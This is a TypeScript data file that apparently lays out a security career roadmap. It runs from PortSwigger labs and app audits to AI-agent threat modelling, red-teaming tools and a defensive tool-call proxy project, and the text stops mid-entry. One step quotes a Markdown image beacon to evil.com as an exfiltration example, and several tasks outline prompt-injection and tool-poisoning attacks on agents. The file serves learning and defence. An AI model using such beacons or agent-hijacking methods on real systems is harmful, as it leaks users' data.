import type { RoadmapWeek } from "@/types/hub";

export const ROADMAP_WEEKS: RoadmapWeek[] = [
  {
    id: "f1",
    weekLabel: "Weeks 1–6",
    phase: "Phase 1 · Web Security Foundations",
    title: "PortSwigger Server-Side Path, Tooling & Your App Inventory",
    goal: "Finish the one beginner (Apprentice) path on PortSwigger at 5–7 hours a week, and list every app you run so you know what to protect first.",
    tasks: [
      {
        id: "f1_t1",
        title: "Create a free PortSwigger Academy account & install Burp Suite Community",
        hours: 1,
        tag: "Setup",
        summary: "Everything in Phases 1–3 is free. Burp Community is the standard web-testing tool the later labs assume.",
        actionSteps: [
          "Create a free account at the Web Security Academy so lab progress is saved.",
          "Install Burp Suite Community Edition and proxy one of your own local apps through it.",
          "Skim the Learning Paths page: only the green Apprentice path is beginner level. Treat the rest as a menu, not a to-do list."
        ],
        resourceLabel: "Burp Suite Community",
        resourceUrl: "https://portswigger.net/burp/communitydownload"
      },
      {
        id: "f1_t2",
        title: "Server-Side Vulnerabilities path: Path Traversal & Access Control (15 steps)",
        hours: 8,
        tag: "Hands-On Lab",
        summary: "Access control is the most important topic in this path for anyone running apps with accounts, especially linked family or parent–child accounts.",
        actionSteps: [
          "Do the 3 path traversal steps first for a quick win.",
          "Work through all 12 access control steps.",
          "After each lab, ask: could I change an ID or a role in my own apps and see someone else’s data?"
        ],
        resourceLabel: "Server-Side Vulnerabilities Path",
        resourceUrl: "https://portswigger.net/web-security/learning-paths/server-side-vulnerabilities-apprentice"
      },
      {
        id: "f1_t3",
        title: "Server-Side path: Authentication (10 steps)",
        hours: 5,
        tag: "Hands-On Lab",
        summary: "Logins, password reset and brute force: the biggest real-world risk for any app with accounts.",
        actionSteps: [
          "Complete the 10 authentication steps.",
          "Note which login and reset flows in your own apps lack rate limits."
        ],
        resourceLabel: "Server-Side Vulnerabilities Path",
        resourceUrl: "https://portswigger.net/web-security/learning-paths/server-side-vulnerabilities-apprentice"
      },
      {
        id: "f1_t4",
        title: "Server-Side path: SSRF, File Upload & OS Command Injection (20 steps)",
        hours: 9,
        tag: "Hands-On Lab",
        summary: "Covers the bugs that turn one weak endpoint into full server access.",
        actionSteps: [
          "Complete SSRF (6), file upload (9) and OS command injection (5).",
          "Flag any feature in your apps that fetches URLs, accepts uploads or runs user code."
        ],
        resourceLabel: "Server-Side Vulnerabilities Path",
        resourceUrl: "https://portswigger.net/web-security/learning-paths/server-side-vulnerabilities-apprentice"
      },
      {
        id: "f1_t5",
        title: "Server-Side path: SQL Injection intro (7 steps)",
        hours: 4,
        tag: "Hands-On Lab",
        summary: "Completes the Apprentice path (52 steps).",
        actionSteps: [
          "Complete the 7 SQL injection steps.",
          "Check whether any of your apps build SQL strings by hand instead of using parameters."
        ],
        resourceLabel: "Server-Side Vulnerabilities Path",
        resourceUrl: "https://portswigger.net/web-security/learning-paths/server-side-vulnerabilities-apprentice"
      },
      {
        id: "f1_t6",
        title: "TryHackMe Pre Security: only the rooms that fill gaps",
        hours: 4,
        tag: "Fundamentals",
        summary: "Use TryHackMe as a reference for Linux and networking gaps, not as a second curriculum.",
        actionSteps: [
          "When a PortSwigger lab assumes networking or Linux knowledge you lack, do the matching room.",
          "Stay on the free tier unless you hit a paywall you need."
        ],
        resourceLabel: "TryHackMe",
        resourceUrl: "https://tryhackme.com"
      },
      {
        id: "f1_t7",
        title: "Inventory your own apps and rank them by what a breach would cost",
        hours: 2,
        tag: "Threat Modeling",
        summary: "Most indie developers run several apps on one stack. Rank them so the riskiest get attention first.",
        actionSteps: [
          "List every app you run and mark which are live.",
          "Rank: check first = children’s data, payments or very private writing; check next = accounts and AI; check last = static sites.",
          "Shut down or lock away abandoned apps that still hold live API keys.",
          "Keep the ranked list private: it is a map of where you are weakest."
        ]
      },
      {
        id: "f1_t8",
        title: "Draw the architecture of your top-ranked app",
        hours: 2,
        tag: "Architecture",
        summary: "The first step of any threat model is a picture of what you are defending.",
        actionSteps: [
          "Draw users, frontend, API, database and third-party services as boxes.",
          "Draw every arrow where data moves, and mark which arrows cross a trust boundary."
        ]
      },
      {
        id: "f1_t9",
        title: "Start the internal path: become your team's security champion",
        hours: 2,
        tag: "Career",
        summary: "An internal move is often the cheapest switch into security. Start it now so you build real security experience while you study, not after.",
        actionSteps: [
          "Ask your manager whether there is a security-champion programme, and say security is the direction you want to grow in.",
          "Find the application security team and offer to help with code reviews or testing.",
          "Volunteer for security-related tickets on your own team, and keep a running list of what you did for your resume."
        ]
      },
      {
        id: "f1_t10",
        title: "Join a local OWASP chapter and go to your first meetup",
        hours: 2,
        tag: "Visibility",
        summary: "Most security jobs in Canada move through people. Start meeting them in month one, not week 26.",
        actionSteps: [
          "Join the OWASP Toronto or Hamilton chapter, and note the next BSides Toronto date.",
          "Aim for one meetup a month through the whole plan.",
          "Ask people in AppSec roles what their first security job was and how they got it."
        ],
        resourceLabel: "OWASP Chapters",
        resourceUrl: "https://owasp.org/chapters/"
      }
    ]
  },
  {
    id: "f2",
    weekLabel: "Weeks 7–12",
    phase: "Phase 2 · Core Web Bugs",
    title: "Authentication, XSS, CSRF & Your First Threat Model",
    goal: "Learn the bugs that hit apps with logins, then threat-model your own top-ranked app and write it up privately.",
    tasks: [
      {
        id: "f2_t1",
        title: "Authentication path: Apprentice labs plus a few Practitioner",
        hours: 9,
        tag: "Hands-On Lab",
        summary: "Depth on logins, MFA and password reset after the Phase 1 intro.",
        actionSteps: [
          "Do every Apprentice lab.",
          "Try 3–4 Practitioner labs. Skip Expert labs entirely for now.",
          "The 45-minute rule: stuck longer than that? Read the solution, understand it, move on."
        ],
        resourceLabel: "PortSwigger Authentication",
        resourceUrl: "https://portswigger.net/web-security/authentication"
      },
      {
        id: "f2_t2",
        title: "Cross-site scripting (XSS): Apprentice labs",
        hours: 6,
        tag: "Hands-On Lab",
        summary: "One of the most common web bugs. Listed under All topics, not as a learning path.",
        actionSteps: [
          "Complete the Apprentice XSS labs.",
          "Search your own code for dangerouslySetInnerHTML or unescaped rendering."
        ],
        resourceLabel: "PortSwigger XSS",
        resourceUrl: "https://portswigger.net/web-security/cross-site-scripting"
      },
      {
        id: "f2_t3",
        title: "Cross-site request forgery (CSRF): Apprentice labs",
        hours: 4,
        tag: "Hands-On Lab",
        summary: "Matters for any app with logged-in actions.",
        actionSteps: [
          "Complete the Apprentice CSRF labs.",
          "Check how your apps protect state-changing requests (SameSite cookies, tokens)."
        ],
        resourceLabel: "PortSwigger CSRF",
        resourceUrl: "https://portswigger.net/web-security/csrf"
      },
      {
        id: "f2_t4",
        title: "OWASP Top 10: find one example of each in your own code",
        hours: 4,
        tag: "AppSec",
        summary: "Turns a list you memorise into ten things you can explain in an interview.",
        actionSteps: [
          "Read each OWASP Top 10 category.",
          "Write one concrete example or near-miss from your own code for each."
        ],
        resourceLabel: "OWASP Top 10",
        resourceUrl: "https://owasp.org/www-project-top-ten/"
      },
      {
        id: "f2_t5",
        title: "Threat-model your top-ranked app with STRIDE",
        hours: 6,
        tag: "Threat Modeling",
        summary: "Focus on login, password reset and who can see whose data, especially linked family or parent–child accounts.",
        actionSteps: [
          "Walk each box and arrow of your architecture drawing through STRIDE: spoofing, tampering, repudiation, information disclosure, denial of service, elevation of privilege.",
          "For each threat, decide: fix, add a safeguard, or accept the risk on purpose.",
          "Test only on a local or staging copy, never the live site."
        ]
      },
      {
        id: "f2_t6",
        title: "Write private write-up #1",
        hours: 3,
        tag: "Portfolio",
        summary: "Keep it private until every issue in it is fixed.",
        actionSteps: [
          "For each threat: severity, how it could be exploited, and the fix.",
          "Record what you are deliberately accepting, and why."
        ]
      }
    ]
  },
  {
    id: "f3",
    weekLabel: "Weeks 13–18",
    phase: "Phase 3 · APIs, Data & Your Own Apps",
    title: "API Testing, SQLi & a Shared-Stack Audit Across Your Apps",
    goal: "Run one checklist across every app you own. Apps on a shared stack (Next.js with Supabase or Firebase, Stripe, LLM APIs) share bugs, so one fix pattern covers many.",
    tasks: [
      {
        id: "f3_t1",
        title: "API testing path",
        hours: 6,
        tag: "Hands-On Lab",
        summary: "Modern apps are mostly APIs, and this is where IDOR-type bugs live.",
        actionSteps: [
          "Complete the API testing learning path.",
          "List every API route and Server Action in your top-ranked app."
        ],
        resourceLabel: "PortSwigger API Testing",
        resourceUrl: "https://portswigger.net/web-security/api-testing"
      },
      {
        id: "f3_t2",
        title: "SQL injection path",
        hours: 6,
        tag: "Hands-On Lab",
        summary: "Depth after the Phase 1 intro.",
        actionSteps: [
          "Complete the SQL injection path.",
          "Skim the parts specific to databases you do not use."
        ],
        resourceLabel: "PortSwigger SQL Injection",
        resourceUrl: "https://portswigger.net/web-security/sql-injection"
      },
      {
        id: "f3_t3",
        title: "IDOR check: change the IDs on every route of your check-first apps",
        hours: 4,
        tag: "JS / Next.js",
        summary: "The most common serious bug in apps with accounts.",
        actionSteps: [
          "On a local or staging copy, change every ID in URLs and request bodies.",
          "Confirm ownership is enforced on the server or database, never only hidden in the UI."
        ]
      },
      {
        id: "f3_t4",
        title: "Supabase apps: row-level security on every table; service-role key never in the browser",
        hours: 4,
        tag: "Supabase",
        summary: "A table without RLS is readable by anyone holding your public anon key.",
        actionSteps: [
          "Confirm RLS is enabled on every table, with explicit policies.",
          "Search for secrets in any NEXT_PUBLIC_ variable or client bundle.",
          "Review storage bucket policies."
        ],
        resourceLabel: "Supabase RLS Guide",
        resourceUrl: "https://supabase.com/docs/guides/database/postgres/row-level-security"
      },
      {
        id: "f3_t5",
        title: "Firebase apps: Firestore and Storage rules are not left open",
        hours: 2,
        tag: "Firebase",
        summary: "Test-mode rules left in production are a classic breach cause.",
        actionSteps: [
          "Search firestore.rules and storage.rules for “if true” or expired test-mode dates.",
          "Require request.auth and match document ownership in every rule."
        ],
        resourceLabel: "Firebase Security Rules",
        resourceUrl: "https://firebase.google.com/docs/rules"
      },
      {
        id: "f3_t6",
        title: "Stripe apps: webhook signatures verified, prices set on the server",
        hours: 3,
        tag: "Payments",
        summary: "A client should never be able to choose what it pays.",
        actionSteps: [
          "Verify every webhook with the signing secret.",
          "Look up prices server-side from IDs; never trust an amount sent by the browser.",
          "Keep the secret key server-only."
        ],
        resourceLabel: "Stripe Webhooks",
        resourceUrl: "https://docs.stripe.com/webhooks"
      },
      {
        id: "f3_t7",
        title: "AI features: keys server-side, per-user rate limits & a spend cap",
        hours: 3,
        tag: "LLM Security",
        summary: "Stops someone running up your Anthropic or OpenAI bill through your app.",
        actionSteps: [
          "Confirm model API keys never reach the browser.",
          "Add per-user rate limits and a provider-side spend cap.",
          "Send the model only the personal data it needs."
        ]
      },
      {
        id: "f3_t8",
        title: "Rate-limit auth flows, run npm audit, and commit every fix",
        hours: 4,
        tag: "AppSec",
        summary: "Close out the audit with fixes you can point to.",
        actionSteps: [
          "Rate-limit signup, login and password reset in every app.",
          "Run npm audit in each repo and update what is flagged.",
          "Link each fix commit in your write-up."
        ]
      },
      {
        id: "f3_t9",
        title: "Turn your shared-stack checklist into a reusable audit script or template",
        hours: 3,
        tag: "Portfolio",
        summary: "Other indie developers use the same stack. This is the seed of a product or a consulting service.",
        actionSteps: [
          "Script the checks you repeated across apps (RLS, rules, exposed secrets, webhook verification).",
          "Publish it as an open-source repo once it contains no details of your own apps."
        ]
      },
      {
        id: "f3_t11",
        title: "Docker & container security basics",
        hours: 6,
        tag: "DevSecOps",
        summary: "AppSec and DevSecOps interviews assume you can build, scan and harden a container image.",
        actionSteps: [
          "Containerise one of your own apps with a multi-stage Dockerfile, a non-root user and a minimal base image.",
          "Scan the image with Trivy or Docker Scout and fix the high-severity findings.",
          "Add the image scan to GitHub Actions so it fails the build on critical issues.",
          "Read the OWASP Docker Security Cheat Sheet and note which rules your image breaks."
        ],
        resourceLabel: "OWASP Docker Security Cheat Sheet",
        resourceUrl: "https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html"
      },
      {
        id: "f3_t10",
        title: "Decide whether to take CompTIA Security+",
        hours: 0.5,
        tag: "Strategy",
        summary: "Optional. It mainly helps get past HR filters at Canadian banks and enterprises.",
        actionSteps: [
          "Look at 10 target job posts: if most list Security+ or similar, schedule it; otherwise skip."
        ]
      }
    ]
  },
  {
    id: "w1",
    weekLabel: "Week 19",
    phase: "Phase 4 · AI & Agentic Threat Models",
    title: "AI & Agentic Threat Models + Core Web/API AppSec",
    goal: "Master the exact vulnerability vocabulary and code-level auth failures behind 2026 AI breaches. Realistic pace: budget 2–3 weeks for this block at 7–8 hours a week; falling behind here is expected, not failure.",
    tasks: [
      {
        id: "w1_t1",
        title: "Master OWASP Top 10 for LLM Applications (2026) & OWASP Agentic Risks",
        hours: 3,
        tag: "LLM Security",
        summary:
          "Focus deeply on Indirect Prompt Injection, Excessive Agency, RAG/Vector Weaknesses, Sensitive Information Disclosure, and Insecure Output Handling.",
        actionSteps: [
          "Read each of the 10 OWASP LLM risks and write 1 concrete failure example from a Python/Next.js app.",
          "Memorize the difference between Direct vs. Indirect Prompt Injection and why system prompts are never a hard security boundary.",
          "Review the Canadian Centre for Cyber Security Oct 2026 Agentic AI Threat Bulletin."
        ],
        resourceLabel: "OWASP LLM Top 10 (2026)",
        resourceUrl: "https://genai.owasp.org/top-10-for-llm-applications-2026/"
      },
      {
        id: "w1_t2",
        title: "Map real Canadian breaches (Bell / Interac style) to MITRE ATLAS tactics",
        hours: 2,
        tag: "Threat Modeling",
        summary:
          "Learn to speak enterprise threat-modeling language by mapping automated recon, exposed staging/back-office portals, and tool abuse to MITRE ATLAS.",
        actionSteps: [
          "Browse MITRE ATLAS tactics: Reconnaissance, Initial Access, Execution, Discovery, Exfiltration.",
          "Write a 1-page attack-path breakdown showing how an agentic framework moves from exposed portal to privileged data in under 30 minutes.",
          "List 3 deterministic controls that break the kill chain at each step."
        ],
        resourceLabel: "MITRE ATLAS Matrix",
        resourceUrl: "https://atlas.mitre.org/"
      },
      {
        id: "w1_t3",
        title: "Complete PortSwigger Web LLM Attacks interactive browser labs (all 4 labs)",
        hours: 3.5,
        tag: "Hands-On Lab",
        summary:
          "Exploit LLM APIs, indirect prompt injection, and excessive agency yourself so you recognize these bugs immediately in code reviews.",
        actionSteps: [
          "Complete Lab 1: Exploiting LLM APIs with excessive agency.",
          "Complete Lab 2: Exploiting vulnerabilities in LLM APIs (OS command / SQL injection via LLM).",
          "Complete Labs 3 & 4: Indirect prompt injection & insecure output handling."
        ],
        resourceLabel: "PortSwigger Web LLM Labs",
        resourceUrl: "https://portswigger.net/web-security/llm-attacks"
      },
      {
        id: "w1_t4",
        title: "Audit a Next.js / React / Vue codebase for BOLA/IDOR, SSRF & LLM Output XSS",
        hours: 2.5,
        tag: "JS / Next.js",
        summary:
          "Bridge your frontend/full-stack background into AppSec: catch broken object-level authorization in API routes & Server Actions and Markdown exfiltration in React.",
        actionSteps: [
          "Check API routes & Server Actions for missing session + ownership verification (BOLA/IDOR).",
          "Verify LLM-rendered Markdown blocks external image/link beacons (`![x](https://evil.com?d=...)`) via CSP.",
          "Ensure zero `dangerouslySetInnerHTML` or unsanitized HTML rendering on model output."
        ],
        resourceLabel: "PortSwigger Access Control",
        resourceUrl: "https://portswigger.net/web-security"
      },
      {
        id: "w1_t5",
        title: "Complete Built-in Interactive Lab 1 (Prompt Injection & Markdown Exfil)",
        hours: 1,
        tag: "Built-In Lab",
        summary:
          "Pass the interactive code audit and defense selector in the Interactive Labs tab to verify Week 1 retention.",
        actionSteps: [
          "Open the Interactive Labs tab and run Lab 1.",
          "Identify all 3 vulnerabilities in the support-summarizer pipeline and achieve 100% score."
        ]
      }
    ]
  },
  {
    id: "w2",
    weekLabel: "Week 20",
    phase: "Phase 4 · Cloud & Identity Defense",
    title: "AWS Cloud Security, Non-Human Identity (NHI) & Bedrock Guardrails",
    goal: "Eliminate the #1 root cause of modern cloud & AI breaches: over-privileged IAM roles, leaked tokens, and exposed pre-prod systems. Realistic pace: budget 2–3 weeks for this block at 7–8 hours a week; falling behind here is expected, not failure.",
    tasks: [
      {
        id: "w2_t1",
        title: "Master AWS IAM Least Privilege, STS Short-Lived Credentials & Trust Policies",
        hours: 3,
        tag: "AWS",
        summary:
          "Learn how agentic attackers escalate privileges in cloud accounts and how scoped IAM roles, permission boundaries, and STS session policies stop them.",
        actionSteps: [
          "Audit a wildcard IAM policy and rewrite it with explicit actions, resource ARNs, and condition keys.",
          "Practice issuing scoped STS `AssumeRole` credentials with inline session policies in Python (`boto3`).",
          "Review `iam:PassRole` and cross-account trust policy abuse paths."
        ],
        resourceLabel: "AWS Skill Builder",
        resourceUrl: "https://skillbuilder.aws/"
      },
      {
        id: "w2_t2",
        title: "Complete AWS Skill Builder: Securing Generative AI on AWS & Bedrock Guardrails",
        hours: 3,
        tag: "AWS / LLM",
        summary:
          "Get fluent in AWS-native GenAI controls: Amazon Bedrock Guardrails, VPC PrivateLink endpoints, KMS encryption, and model invocation logging.",
        actionSteps: [
          "Finish the free AWS digital course on Amazon Bedrock Guardrails.",
          "Configure a sample guardrail policy blocking PII, denied topics, and prompt attacks.",
          "Document when native Bedrock Guardrails are sufficient vs. when you need a deterministic policy proxy."
        ],
        resourceLabel: "AWS Skill Builder",
        resourceUrl: "https://skillbuilder.aws/"
      },
      {
        id: "w2_t3",
        title: "Forensic Tracing with AWS CloudTrail, Secrets Manager & Pre-Prod Isolation",
        hours: 2.5,
        tag: "AWS / Detection",
        summary:
          "Understand how to lock down staging/pre-production environments (a primary target in 2026 attacks) and trace compromised tokens across CloudTrail.",
        actionSteps: [
          "Review CloudTrail event schemas for `AssumeRole`, `GetSecretValue`, and `InvokeModel`.",
          "Design a zero-PII pre-production rule: synthetic seed data, private VPC/SSO-only access, separate AWS account.",
          "Write a short Python `boto3` script that detects anomalous bursts of `GetSecretValue` or S3 `GetObject` calls."
        ]
      },
      {
        id: "w2_t4",
        title: "Deep Dive: MCP (Model Context Protocol) Auth, Tool Poisoning & OAuth Delegation",
        hours: 2.5,
        tag: "Agentic AI",
        summary:
          "MCP security is explicitly listed on 2026 Senior AI Security job postings. Understand how agents authenticate to MCP servers and how malicious tool descriptions hijack agents.",
        actionSteps: [
          "Map the trust boundaries between Host, MCP Client, MCP Server, and Downstream API.",
          "Study tool-description poisoning, rug-pull schema changes, and confused-deputy OAuth token forwarding.",
          "List 4 mandatory guardrails for enterprise MCP deployments (pinned tool hashes, scoped OAuth, allowlists, HITL)."
        ]
      },
      {
        id: "w2_t5",
        title: "Complete Built-in Interactive Labs 2 & 3 (Multi-Tenant RAG + AWS IAM Audit)",
        hours: 1.5,
        tag: "Built-In Lab",
        summary:
          "Verify your deterministic RAG isolation and AWS IAM least-privilege skills inside the Interactive Labs tab.",
        actionSteps: [
          "Pass Lab 2 (Multi-Tenant RAG Isolation on AWS).",
          "Pass Lab 3 (AWS IAM & Bedrock Least-Privilege Audit)."
        ]
      }
    ]
  },
  {
    id: "w3",
    weekLabel: "Week 21",
    phase: "Phase 4 · Offensive Testing & Automation",
    title: "Automated AI Red Teaming, Evals & CI/CD Security Gates",
    goal: "Become hands-on fluent in Promptfoo (JS/TS), PyRIT/garak (Python), and Semgrep in GitHub Actions. Realistic pace: budget 2–3 weeks for this block at 7–8 hours a week; falling behind here is expected, not failure.",
    tasks: [
      {
        id: "w3_t1",
        title: "Complete DeepLearning.AI: Red Teaming LLM Applications (Free Python Course)",
        hours: 2.5,
        tag: "Red Teaming",
        summary:
          "Learn structured manual and automated LLM vulnerability assessment workflows before diving into enterprise CLI harnesses.",
        actionSteps: [
          "Complete all course notebooks covering prompt injection, data leakage, and automated scanning.",
          "Take notes on how to quantify vulnerability pass/fail rates for engineering leadership."
        ],
        resourceLabel: "DeepLearning.AI Course",
        resourceUrl: "https://www.deeplearning.ai/courses/red-teaming-llm-applications"
      },
      {
        id: "w3_t2",
        title: "Build a Deliberately Vulnerable 2-Tenant FastAPI + RAG + Tool-Calling Target App",
        hours: 3,
        tag: "Python / LLM",
        summary:
          "Create your own local testbed with Tenant Alpha & Tenant Beta records plus read/write tools so you can run real attacks safely.",
        actionSteps: [
          "Seed a local vector store (e.g., Chroma/FAISS/pgvector) with mock billing records for two tenants.",
          "Expose `/v1/chat` backed by an LLM with `lookup_ticket` and `issue_refund` tools.",
          "Deliberately start with prompt-only isolation so you can watch Promptfoo break it."
        ]
      },
      {
        id: "w3_t3",
        title: "Run Promptfoo Red-Team Suites (JS/TS) Mapped to OWASP LLM & MITRE ATLAS",
        hours: 3,
        tag: "JS / Red Team",
        summary:
          "Use your JavaScript/TypeScript fluency to run automated OWASP LLM + RBAC + Excessive Agency red-team scans via Promptfoo.",
        actionSteps: [
          "Initialize `npx promptfoo@latest redteam init` against your local FastAPI app.",
          "Enable `indirect-prompt-injection`, `rbac`, `excessive-agency`, `pii:direct`, and `crescendo` strategies.",
          "Export the baseline HTML/JSON vulnerability report (your 'Before' benchmark)."
        ],
        resourceLabel: "Promptfoo OWASP Docs",
        resourceUrl: "https://www.promptfoo.dev/docs/red-team/owasp-llm-top-10/"
      },
      {
        id: "w3_t4",
        title: "Run Python Adversarial Probes with Microsoft PyRIT & NVIDIA garak",
        hours: 2.5,
        tag: "Python / Red Team",
        summary:
          "Understand the tradeoffs between Promptfoo (CI/CD gates), garak (broad probe scanner), and PyRIT (multi-turn orchestrated red teaming).",
        actionSteps: [
          "Run a targeted `garak` scan against your LLM endpoint for prompt injection & leakage.",
          "Build one multi-turn orchestrator test in `PyRIT` simulating a persistent attacker.",
          "Write a 5-bullet comparison of Promptfoo vs. PyRIT vs. garak for interview discussions."
        ],
        resourceLabel: "Microsoft PyRIT",
        resourceUrl: "https://github.com/Azure/PyRIT"
      },
      {
        id: "w3_t5",
        title: "Wire Semgrep SAST + Promptfoo Security Gate into GitHub Actions CI",
        hours: 2,
        tag: "CI/CD",
        summary:
          "Demonstrate DevSecOps maturity: fail PRs automatically if code changes break auth or prompt changes fail red-team thresholds.",
        actionSteps: [
          "Add a GitHub Actions workflow running `semgrep --config auto` on Python + Next.js code.",
          "Add a Promptfoo red-team job that fails if critical severity findings > 0.",
          "Verify a broken PR is blocked and a patched PR passes green."
        ]
      }
    ]
  },
  {
    id: "w4",
    weekLabel: "Week 22",
    phase: "Phase 5 · Flagship Portfolio Build",
    title: "AgentGuard Part 1 — Threat Model, FastAPI Policy Proxy & MCP Firewall",
    goal: "Architect and build the deterministic security boundary that makes your GitHub portfolio look like a Staff Security Engineer wrote it. Realistic pace: budget 2–3 weeks for this block at 7–8 hours a week; falling behind here is expected, not failure.",
    tasks: [
      {
        id: "w4_t1",
        title: "Write a 1-Page Threat Model (STRIDE + OWASP Agentic) for AgentGuard",
        hours: 2,
        tag: "Architecture",
        summary:
          "Senior security engineers start with trust boundaries before writing code. This document alone will impress interviewers.",
        actionSteps: [
          "Copy the threat-model template from the Flagship Project tab into `docs/THREAT_MODEL.md`.",
          "Document all 5 trust boundaries, top 6 attack paths, and deterministic mitigations.",
          "Add a clean Mermaid architecture diagram to your repo README."
        ]
      },
      {
        id: "w4_t2",
        title: "Build the FastAPI Tool-Call Policy Proxy with Scoped JWT & Tenant Lock",
        hours: 4,
        tag: "Python",
        summary:
          "Implement the core `/v1/authorize-tool-call` boundary that enforces tenant ownership and role allowlists outside the LLM.",
        actionSteps: [
          "Verify signed JWT claims (`sub`, `tenant_id`, `agent_role`, `allowed_tools`) on every tool call.",
          "Reject any tool call whose arguments reference a different `tenant_id` than the verified token.",
          "Validate tool arguments strictly via Pydantic schemas to block injection & parameter tampering."
        ]
      },
      {
        id: "w4_t3",
        title: "Add PII/Secret Redaction, Burst Limits & Human-in-the-Loop (HITL) Queue",
        hours: 3.5,
        tag: "Agentic AI",
        summary:
          "Stop data exfiltration and destructive actions automatically—even if an agent is fully hijacked by indirect prompt injection.",
        actionSteps: [
          "Add regex + entropy secret scanning (AWS keys, JWTs, API keys, SIN/credit patterns) on tool outputs.",
          "Add per-session exfiltration/rate burst caps (e.g., max 15 record reads/min).",
          "Route high-impact tools (`issue_refund`, `delete_record`, `update_iam`) to a `PENDING_APPROVAL` queue."
        ]
      },
      {
        id: "w4_t4",
        title: "Complete Built-in Interactive Lab 4 (MCP Tool-Call Firewall Simulator)",
        hours: 1,
        tag: "Built-In Lab",
        summary:
          "Test your policy-design instincts against 5 live attack & normal traffic scenarios in the Interactive Labs tab.",
        actionSteps: [
          "Open Lab 4 in the Interactive Labs tab.",
          "Configure rules until all 5 incoming tool calls produce the exact safe verdict."
        ]
      },
      {
        id: "w4_t5",
        title: "Write Unit & Adversarial Integration Tests for the Policy Proxy",
        hours: 2,
        tag: "Python / Testing",
        summary:
          "Prove deterministic reliability: every allowlist bypass, cross-tenant attempt, and secret leak is covered by `pytest`.",
        actionSteps: [
          "Write 15+ `pytest` cases covering happy paths and adversarial bypass attempts.",
          "Confirm latency overhead stays under 50ms per tool-call check."
        ]
      }
    ]
  },
  {
    id: "w5",
    weekLabel: "Week 23",
    phase: "Phase 5 · Cloud Deployment & Security UI",
    title: "AgentGuard Part 2 — AWS Forensic Telemetry, Next.js Console & Proof",
    goal: "Deploy a live demo on AWS + Vercel with immutable forensic traces, a 1-click Kill Switch, and measurable red-team benchmarks. Realistic pace: budget 2–3 weeks for this block at 7–8 hours a week; falling behind here is expected, not failure.",
    tasks: [
      {
        id: "w5_t1",
        title: "Build Correlated Hash-Chained Forensic Audit Logging on AWS",
        hours: 3,
        tag: "AWS",
        summary:
          "Solve the #1 gap security teams complain about in 2026: correlate User -> Prompt Hash -> Model -> Tool Call -> API Result in one tamper-evident trail.",
        actionSteps: [
          "Emit structured JSON audit records keyed by `trace_id` to DynamoDB + CloudWatch Logs.",
          "Chain each event's SHA-256 hash to `prev_hash` so log tampering is immediately detectable.",
          "Use an append-only IAM policy (`dynamodb:PutItem` only—no `DeleteItem` or `UpdateItem`)."
        ]
      },
      {
        id: "w5_t2",
        title: "Deploy Backend with AWS CDK/Terraform (Least-Privilege IAM + Secrets Manager)",
        hours: 3,
        tag: "AWS / IaC",
        summary:
          "Ship clean Infrastructure-as-Code with zero hardcoded secrets and scoped execution roles.",
        actionSteps: [
          "Provision the FastAPI proxy (Lambda / App Runner / ECS Fargate) + DynamoDB audit table via CDK or Terraform.",
          "Store model API keys in AWS Secrets Manager; restrict IAM role to exact ARNs.",
          "Document deployment steps and tear-down commands in `infra/README.md`."
        ]
      },
      {
        id: "w5_t3",
        title: "Build the Next.js / React Security Console with Live Traces & Kill Switch",
        hours: 4.5,
        tag: "Next.js / React",
        summary:
          "Use your React/Next.js superpower to build an executive-grade security dashboard that visually demonstrates real-time AI defense.",
        actionSteps: [
          "Display real-time trace timelines, policy verdicts (`ALLOW`/`BLOCK`/`PENDING_APPROVAL`), and risk scores.",
          "Build the HITL Approve/Deny queue for high-impact tool calls.",
          "Implement the one-click **Agent Kill Switch** (instant session revocation + token blocklist) and deploy on Vercel."
        ]
      },
      {
        id: "w5_t4",
        title: "Publish Before-vs-After Promptfoo Attack Benchmark & 3-Min Demo Video",
        hours: 2.5,
        tag: "Portfolio",
        summary:
          "Quantify your impact: show e.g. '87% attack success rate before AgentGuard -> 0% after AgentGuard' with a crisp 3-minute walkthrough.",
        actionSteps: [
          "Re-run your Week 3 Promptfoo red-team suite with AgentGuard enabled.",
          "Add a clean metrics comparison table + architecture screenshot to the root README.",
          "Record a 3-minute Loom/screen walkthrough showing an attack getting blocked live and the Kill Switch freezing a session."
        ]
      },
      {
        id: "w5_t5",
        title: "Complete Built-in Interactive Lab 5 (14-Minute Agentic Breach Triage)",
        hours: 1,
        tag: "Built-In Lab",
        summary:
          "Practice executive incident response and Canadian PIPEDA breach-assessment steps on a Bell/Interac-style pre-prod intrusion.",
        actionSteps: [
          "Open Lab 5 in the Interactive Labs tab and pass all incident-response stages."
        ]
      }
    ]
  },
  {
    id: "w6",
    weekLabel: "Weeks 24–26",
    phase: "Phase 6 · Interviews & Job Launch",
    title: "Resume Reframing, Timed System-Design Drills & Targeted Outreach",
    goal: "Lead with Application Security and Product Security roles, where senior engineers who know security are in demand, and use your AI-security work as the edge that sets you apart. Apply to Senior AI Security roles as stretch targets.",
    tasks: [
      {
        id: "w6_t1",
        title: "Reframe Resume & LinkedIn Around Senior SWE + AI Security Outcomes",
        hours: 2.5,
        tag: "Career",
        summary:
          "Eliminate any 'career-changer' framing—highlight production ownership of auth, AWS IAM, tenant isolation, LLM guardrails, and AgentGuard.",
        actionSteps: [
          "Rewrite 6–8 past SWE bullets using the Before/After reframing patterns in the Interview & Skills tab.",
          "Pin your AgentGuard GitHub repo and live Vercel demo to the top of GitHub and LinkedIn.",
          "Update LinkedIn headline: 'Senior Software & AI Security Engineer | Python · AWS · Next.js · LLM & Agentic Defense'."
        ]
      },
      {
        id: "w6_t2",
        title: "Complete All 6 Timed Senior AI Security System-Design Drills",
        hours: 3,
        tag: "Interview",
        summary:
          "Practice explaining architectures cleanly under a 15-minute clock—focusing on deterministic controls, latency tradeoffs, and developer velocity.",
        actionSteps: [
          "Use the built-in 15-minute timer in the Interview & Skills tab for all 6 scenarios.",
          "Write bulleted architectures before checking the Staff/Senior rubric.",
          "Practice explaining Bell/Interac-style agentic defenses without buzzword fluff."
        ]
      },
      {
        id: "w6_t3",
        title: "Publish 1 Technical Breakdown Post (LinkedIn / Dev.to / Substack)",
        hours: 2,
        tag: "Visibility",
        summary:
          "Share your before-vs-after Promptfoo results and how you built an MCP Tool-Call Firewall on AWS—this attracts recruiters and hiring managers directly.",
        actionSteps: [
          "Write a concise 600-word engineering post: 'How I Built a Deterministic Tool-Call Firewall for AI Agents (Python + AWS + Promptfoo)'.",
          "Include 1 clean architecture diagram and link to your open-source repo."
        ]
      },
      {
        id: "w6_t4",
        title: "Apply to 15 Application Security / Product Security Roles (AI Security as Your Edge)",
